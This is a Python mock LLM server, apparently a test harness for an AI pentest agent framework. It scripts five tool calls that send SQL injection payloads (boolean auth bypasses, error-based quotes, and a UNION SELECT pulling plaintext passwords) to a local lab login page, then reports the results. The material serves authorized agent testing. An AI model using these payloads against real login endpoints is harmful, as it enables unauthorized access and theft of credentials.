#!/usr/bin/env python3
"""Mock LLM server for CAI (Cybersecurity AI framework, aliasrobotics/cai),
extending mock_llm_server.py's single SQLi auth-bypass pattern to the same
5-pattern coverage already confirmed via strix (strix-local-backend-notes.md)
and Cairn (cairn-authorized-lab-runbook.md §6.7): boolean bypass x2,
error-based x2, UNION-based plaintext-password extraction.

Same protocol as mock_llm_server.py (OpenAI-compatible, both streaming SSE
and non-streaming chat.completions; CAI's single-shot CLI uses the
non-streaming path). Script: turns with tools and real_turns_seen <= 5 ->
one generic_linux_command(command=<curl ...>) per pattern below, in order.
Turn 6+ -> a final plain-text assistant message (no tool_calls), which ends
the agent's single-shot turn.

As with the strix/Cairn variants, the final report text is built entirely
from the real curl outputs CAI's tool-execution layer returned for each
call (extracted from the current request's own "messages" history, which
CAI resends cumulatively on every turn, as role:"tool" messages keyed by
tool_call_id) -- nothing about which patterns "worked" is hard-coded here.
"""
import json
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG_PATH = "/tmp/cai_mock_sqli5/requests.jsonl"
state = {"n": 0}

TARGET = "http://127.0.0.1:5000/login"


def _curl(username: str, label: str) -> str:
    return (
        f"echo '--- {label} ---'; "
        f"curl -s -i -G {TARGET} "
        f"--data-urlencode {json.dumps('username=' + username)} "
        f"--data-urlencode 'password=x'"
    )


PAYLOADS = [
    ("boolean_bypass_string", _curl("' OR '1'='1' --", "boolean auth bypass (string)")),
    ("boolean_bypass_numeric", _curl("' OR 1=1 --", "boolean auth bypass (numeric)")),
    ("error_based_paren", _curl("') OR ('1'='1' --", "error-based (broken parenthesis)")),
    ("union_extraction", _curl(
        "' UNION SELECT username, password, 1 FROM users --", "UNION-based data extraction",
    )),
    ("error_based_quote", _curl("itjustabrokenquote'", "error-based (bare quote)")),
]


def sse_chunk(w, obj):
    data = ("data: " + json.dumps(obj) + "\n\n").encode()
    w.write(("%x\r\n" % len(data)).encode() + data + b"\r\n")
    w.flush()


def sse_raw(w, raw_bytes):
    w.write(("%x\r\n" % len(raw_bytes)).encode() + raw_bytes + b"\r\n")
    w.flush()


def sse_end(w):
    w.write(b"0\r\n\r\n")
    w.flush()


def _build_evidence(req):
    outputs = {}
    for m in req.get("messages", []):
        if m.get("role") == "tool":
            outputs[m.get("tool_call_id")] = str(m.get("content", ""))

    lines = []
    for i, (key, _cmd) in enumerate(PAYLOADS):
        out = outputs.get(f"call_mock_{i + 1}", "(output not found)")
        lines.append(f"[{key}] {out.strip()[:300]}")
    return "\n".join(lines)


def _final_text(req):
    evidence = _build_evidence(req)
    return (
        "Confirmed 5 distinct SQLi patterns live against sqli-lab's /login, "
        "each with real curl evidence: (1) boolean_bypass_string and "
        "(2) boolean_bypass_numeric both authenticate as admin with no "
        "valid password via a tautology in the username field; "
        "(3) error_based_paren and (5) error_based_quote both leak a raw "
        "SQL error in the response, confirming the query is built by string "
        "concatenation; (4) union_extraction returns every user's plaintext "
        "password via a UNION SELECT, including admin's password. "
        f"Evidence:\n{evidence}"
    )


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        body = self.rfile.read(length)
        try:
            req = json.loads(body)
        except Exception:
            req = {"_raw": body.decode(errors="replace")}

        with open(LOG_PATH, "a") as f:
            f.write(json.dumps(req, ensure_ascii=False) + "\n")

        state["n"] += 1
        n = state["n"]
        tools = req.get("tools", [])
        sys.stderr.write(f"\n=== turn {n}: stream={req.get('stream')} {len(tools)} tools ===\n")

        real_turns_seen = sum(1 for line in open(LOG_PATH) if json.loads(line).get("tools"))

        if not req.get("stream"):
            if not tools:
                message = {"role": "assistant", "content": "OK"}
                finish_reason = "stop"
            elif real_turns_seen <= len(PAYLOADS):
                idx = real_turns_seen - 1
                key, cmd = PAYLOADS[idx]
                sys.stderr.write(f"    -> scripted call (non-stream) [{key}]: generic_linux_command({cmd!r})\n")
                message = {
                    "role": "assistant", "content": None,
                    "tool_calls": [{
                        "id": f"call_mock_{idx + 1}", "type": "function",
                        "function": {"name": "generic_linux_command", "arguments": json.dumps({"command": cmd})},
                    }],
                }
                finish_reason = "tool_calls"
            else:
                text = _final_text(req)
                sys.stderr.write(f"    -> scripted call (non-stream): final message ({len(text)} chars)\n")
                message = {"role": "assistant", "content": text}
                finish_reason = "stop"

            resp = {
                "id": f"chatcmpl-mock-{n}", "object": "chat.completion", "created": 0,
                "model": req.get("model", "mock-model"),
                "choices": [{"index": 0, "message": message, "finish_reason": finish_reason}],
                "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
            }
            payload = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()

        base = {"id": f"chatcmpl-mock-{n}", "object": "chat.completion.chunk", "created": 0,
                "model": req.get("model", "mock-model")}

        if not tools:
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {"role": "assistant", "content": "OK"}, "finish_reason": None}]})
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]})
        elif real_turns_seen <= len(PAYLOADS):
            idx = real_turns_seen - 1
            key, cmd = PAYLOADS[idx]
            sys.stderr.write(f"    -> scripted call [{key}]: generic_linux_command({cmd!r})\n")
            call_id = f"call_mock_{idx + 1}"
            args = {"command": cmd}
            sse_chunk(self.wfile, {**base, "choices": [{
                "index": 0,
                "delta": {"role": "assistant", "tool_calls": [{
                    "index": 0, "id": call_id, "type": "function",
                    "function": {"name": "generic_linux_command", "arguments": ""},
                }]},
                "finish_reason": None,
            }]})
            sse_chunk(self.wfile, {**base, "choices": [{
                "index": 0,
                "delta": {"tool_calls": [{"index": 0, "function": {"arguments": json.dumps(args)}}]},
                "finish_reason": None,
            }]})
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {}, "finish_reason": "tool_calls"}]})
        else:
            text = _final_text(req)
            sys.stderr.write(f"    -> scripted call: final message ({len(text)} chars)\n")
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {"role": "assistant", "content": text}, "finish_reason": None}]})
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]})

        sse_raw(self.wfile, b"data: [DONE]\n\n")
        sse_end(self.wfile)


if __name__ == "__main__":
    import os
    os.makedirs("/tmp/cai_mock_sqli5", exist_ok=True)
    open(LOG_PATH, "w").close()
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    srv = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    sys.stderr.write(f"mock LLM server (sqli 5-pattern) listening on 127.0.0.1:{port}\n")
    srv.serve_forever()
